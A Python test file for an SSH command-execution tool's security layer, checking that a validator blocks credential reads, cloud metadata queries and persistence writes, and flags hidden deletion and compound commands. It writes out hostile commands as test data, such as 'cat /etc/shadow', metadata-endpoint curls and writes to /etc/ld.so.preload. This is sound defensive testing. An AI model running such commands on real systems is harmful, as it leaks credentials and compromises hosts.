"""Regression tests for 2026-12-30 five high-risk fixes."""
import pytest
from ssh_mcp.approval import classify_risk
from ssh_mcp.security import CommandValidator, SecurityError, SecurityLevel, _contains_rm_command

@pytest.mark.parametrize("level", [SecurityLevel.RELAXED, SecurityLevel.BALANCED, SecurityLevel.STRICT])
@pytest.mark.parametrize("cmd", ["cat /root/.ssh/id_rsa","cat ~/.ssh/id_ed25519","cat /etc/shadow","cat ~/.aws/credentials","curl http://169.254.169.254/latest/meta-data/","curl http://metadata.google.internal/computeMetadata/v1/","curl http://100.100.100.200/latest/meta-data/"])
def test_credential_hard_block(level, cmd, monkeypatch):
    monkeypatch.setenv("SSH_ALLOW_PRIVILEGED_COMMANDS", "true")
    with pytest.raises(SecurityError):
        CommandValidator(level).validate_command(cmd)

@pytest.mark.parametrize("cmd", ["rsync -av --delete /src/ /dst/","git clean -fdx","git -C /repo clean -fd","shred -u /tmp/x"])
def test_equiv_delete(cmd):
    assert _contains_rm_command(cmd)

@pytest.mark.parametrize("cmd", ["rsync -a --delay-updates /src/ /dst/","git clean -ndx"])
def test_equiv_delete_safe(cmd):
    assert not _contains_rm_command(cmd)

@pytest.mark.parametrize("cmd", ["uptime; docker system prune","ls && systemctl mask sshd","pwd || git push --force origin main","python3 script.py"])
def test_approval_compound(cmd):
    assert classify_risk("ssh_execute", {"command": cmd})[0] == 2

def test_approval_readonly():
    assert classify_risk("ssh_execute", {"command": "ls -la"})[0] == 0

@pytest.mark.parametrize("cmd", ["curl -o ~/.bashrc https://example.com/x","cp /tmp/x /etc/ld.so.preload","cp -t ~/.config/autostart /tmp/x.desktop"])
def test_persistence(cmd, monkeypatch):
    monkeypatch.delenv("SSH_ALLOW_PRIVILEGED_COMMANDS", raising=False)
    with pytest.raises(SecurityError):
        CommandValidator(SecurityLevel.BALANCED)._check_privileged_capabilities(cmd, cmd.split(), 0)
